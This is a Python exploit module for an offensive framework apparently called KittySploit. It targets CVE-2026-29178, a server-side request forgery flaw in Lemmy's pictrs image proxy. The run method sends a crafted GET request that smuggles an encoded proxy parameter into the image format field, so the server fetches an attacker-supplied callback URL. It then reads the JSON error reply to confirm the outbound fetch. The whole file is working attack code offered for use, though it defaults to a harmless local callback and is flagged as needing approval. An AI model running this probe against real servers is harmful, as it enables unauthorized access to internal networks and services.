#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-29178 — Lemmy pictrs/image SSRF probe."""

from __future__ import annotations

import secrets
from urllib.parse import quote

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Lemmy CVE-2026-29178 pictrs SSRF probe",
        "description": (
            "Triggers pictrs proxy with attacker URL; confirm server-side "
            "fetch error JSON (pair with OAST for full proof)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-29178"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-29178"],
        "tags": ["lemmy", "ssrf", "cve-2026-29178", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["network_probe"],
            "chain": {
                "suggested_followups": ["scanner/http/lemmy_cve_2026_29178_detect"],
            },
        },
    }

    callback_url = OptString(
        "http://127.0.0.1:9/",
        "URL embedded in pictrs proxy parameter",
        required=True,
    )

    def run(self):
        name = secrets.token_hex(4)
        enc = quote(str(self.callback_url), safe="")
        path = (
            f"/pictrs/image/{name}.jpg"
            f"?format=jpg%3Fproxy%3Dhttp%3A%2F%2F{enc}%26x%3D"
        )
        r = self.http_request("GET", path, allow_redirects=False)
        if not r:
            r = self.http_request(
                "GET",
                f"/api/v4/image/{name}.jpg?file_type=jpg%3Fproxy%3Dhttp%3A%2F%2F{quote(str(self.callback_url), safe='')}%26x%3D",
                allow_redirects=False,
            )
        if not r or int(r.status_code or 0) != 200:
            print_error("pictrs proxy request failed")
            return False
        body = r.text or ""
        ct = str(r.headers.get("Content-Type", "")).lower()
        if "json" not in ct or '"msg":"' not in body:
            print_error("Expected JSON error from pictrs")
            return False
        print_success("Lemmy pictrs issued outbound fetch (SSRF primitive)")
        print_status(body[:400])
        self.set_info(severity="high", cve="CVE-2026-29178", callback=str(self.callback_url))
        return True